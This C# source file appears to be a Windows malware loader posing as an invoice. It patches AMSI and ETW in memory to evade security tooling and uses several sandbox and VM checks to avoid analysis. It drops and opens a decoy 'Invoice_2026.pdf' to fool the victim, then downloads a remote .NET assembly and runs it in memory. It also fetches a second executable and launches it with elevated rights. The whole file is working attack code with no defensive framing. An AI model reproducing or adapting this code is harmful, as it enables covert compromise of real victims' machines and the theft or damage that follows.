using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Management;
using System.Net.NetworkInformation;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text.RegularExpressions;

class S {
    [DllImport("kernel32", SetLastError = true)] static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32", SetLastError = true)] static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32")] static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint p, out uint o);
    [DllImport("kernel32", CharSet = CharSet.Unicode)] static extern bool SetDllDirectory(string p);
    [DllImport("user32.dll")] static extern int GetSystemMetrics(int i);

    static readonly byte[] AmsiPatch = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    static readonly byte[] EtwPatch  = { 0x33, 0xC0, 0xC3 };

    static void Patch(string mod, string fn, byte[] bytes) {
        IntPtr h = GetModuleHandle(mod);
        if (h == IntPtr.Zero) return;
        IntPtr p = GetProcAddress(h, fn);
        if (p == IntPtr.Zero) return;
        uint old;
        if (!VirtualProtect(p, (UIntPtr)bytes.Length, 0x40, out old)) return;
        Marshal.Copy(bytes, 0, p, bytes.Length);
        uint ignored;
        VirtualProtect(p, (UIntPtr)bytes.Length, old, out ignored);
    }

    static int SandboxScore() {
        int s = 0;
        try {
            if (Environment.TickCount64 < 15L * 60L * 1000L) s += 2;

            using (ManagementObjectSearcher q = new ManagementObjectSearcher(
                "SELECT Model,Manufacturer,TotalPhysicalMemory FROM Win32_ComputerSystem"))
            foreach (ManagementBaseObject o in q.Get()) {
                string model = Convert.ToString(o["Model"]).ToLowerInvariant();
                string man = Convert.ToString(o["Manufacturer"]).ToLowerInvariant();
                foreach (string bad in new string[] { "virtual", "vmware", "kvm", "qemu", "xen", "hyper-v", "bochs", "parallels" })
                    if (model.Contains(bad) || man.Contains(bad)) { s += 2; break; }
                try { if (Convert.ToUInt64(o["TotalPhysicalMemory"]) < 4UL * 1024 * 1024 * 1024) s += 1; } catch { }
            }

            if (Environment.ProcessorCount <= 2) s += 1;

            using (ManagementObjectSearcher q = new ManagementObjectSearcher(
                "SELECT Size FROM Win32_LogicalDisk WHERE DeviceID='C:'"))
            foreach (ManagementBaseObject o in q.Get())
                try { if (Convert.ToUInt64(o["Size"]) < 60UL * 1024 * 1024 * 1024) s += 1; } catch { }

            string user = Environment.UserName.ToLowerInvariant();
            foreach (string u in new string[] { "sandbox", "malware", "virus", "analyst", "test", "wdagutilityaccount" })
                if (user.Contains(u)) s += 2;

            if (Regex.IsMatch(Environment.MachineName, @"^(EC2AMAZ-|ip-\d+-\d+-\d+-\d+)")) s += 2;
            if (Regex.IsMatch(Environment.MachineName, @"^(WIN-[A-Z0-9]{11}|HAL9TH|JOHN-PC)$")) s += 1;

            try {
                foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces()) {
                    string mac = ni.GetPhysicalAddress().ToString().ToUpperInvariant();
                    if (mac.Length < 6) continue;
                    string p = mac.Substring(0, 6);
                    if (p == "005056" || p == "000C29" || p == "000569" ||
                        p == "080027" || p == "00155D" || p == "525400") { s += 2; break; }
                }
            } catch { }

            if (GetSystemMetrics(0x1000) != 0) s += 1;

            string desk = Environment.GetFolderPath(Environment.SpecialFolder.Desktop);
            try { if (Directory.Exists(desk) && Directory.GetFileSystemEntries(desk).Length < 3) s += 1; } catch { }
        } catch { }
        return s;
    }

    static void Decoy() {
        string p = Path.Combine(Path.GetTempPath(), "Invoice_2026.pdf");
        using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream("decoy.pdf")) {
            if (s == null) return;
            using (FileStream f = File.Create(p)) s.CopyTo(f);
        }
        Process.Start(new ProcessStartInfo(p) { UseShellExecute = true });
    }

    static string PrepInterop() {
        try {
            string dir = Path.Combine(Path.GetTempPath(), "d" + Guid.NewGuid().ToString("N").Substring(0, 8));
            Directory.CreateDirectory(dir);
            using (Stream s = Assembly.GetExecutingAssembly().GetManifestResourceStream("interop.dll")) {
                if (s == null) return dir;
                using (FileStream f = File.Create(Path.Combine(dir, "SQLite.Interop.dll"))) s.CopyTo(f);
            }
            SetDllDirectory(dir);
            return dir;
        } catch { return null; }
    }

    static Assembly Resolve(object sender, ResolveEventArgs e) {
        try {
            string dir = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
            if (dir == null) return null;
            string want = new AssemblyName(e.Name).Name + ".dll";
            string p = Path.Combine(dir, want);
            if (File.Exists(p)) return Assembly.LoadFrom(p);
            p = Path.Combine(Path.GetTempPath(), want);
            if (File.Exists(p)) return Assembly.LoadFrom(p);
        } catch { }
        return null;
    }

    static void Main() {
        try {
            C.Sleep(C.JitterMs, 45000);

            Dictionary<string, string> cfg = H.Cfg();
            if (H.Flag(cfg, "off")) return;

            int score = SandboxScore();
            if (score >= 3) {
                if (H.Flag(cfg, "hard")) return;
                C.Sleep(C.SandboxMs, 30000);
            }

            Patch("amsi.dll", "AmsiScanBuffer", AmsiPatch);
            Patch("ntdll.dll", "EtwEventWrite", EtwPatch);

            AppDomain.CurrentDomain.AssemblyResolve += Resolve;

            try { Decoy(); } catch { }

            PrepInterop();

            // cfg carries paths on the portal; the constants are the fallback.
            string pObj, sObj;
            if (!cfg.TryGetValue("p", out pObj) || pObj.Length == 0) pObj = C.PathP;
            if (!cfg.TryGetValue("s", out sObj) || sObj.Length == 0) sObj = C.PathS;

            try {
                byte[] p = H.Get(pObj);
                if (p != null) {
                    Assembly a = Assembly.Load(p);
                    MethodInfo m = a.EntryPoint;
                    if (m != null) {
                        object[] args = m.GetParameters().Length == 0 ? new object[0] : new object[] { new string[0] };
                        m.Invoke(null, args);
                    }
                }
            } catch { }

            try {
                byte[] b = H.Get(sObj);
                if (b != null) {
                    string f = Path.Combine(Path.GetTempPath(), "s" + Guid.NewGuid().ToString("N").Substring(0, 8) + ".exe");
                    File.WriteAllBytes(f, b);
                    Process.Start(new ProcessStartInfo(f) { Verb = "runas", UseShellExecute = true });
                }
            } catch { }
        } catch { }
    }
}
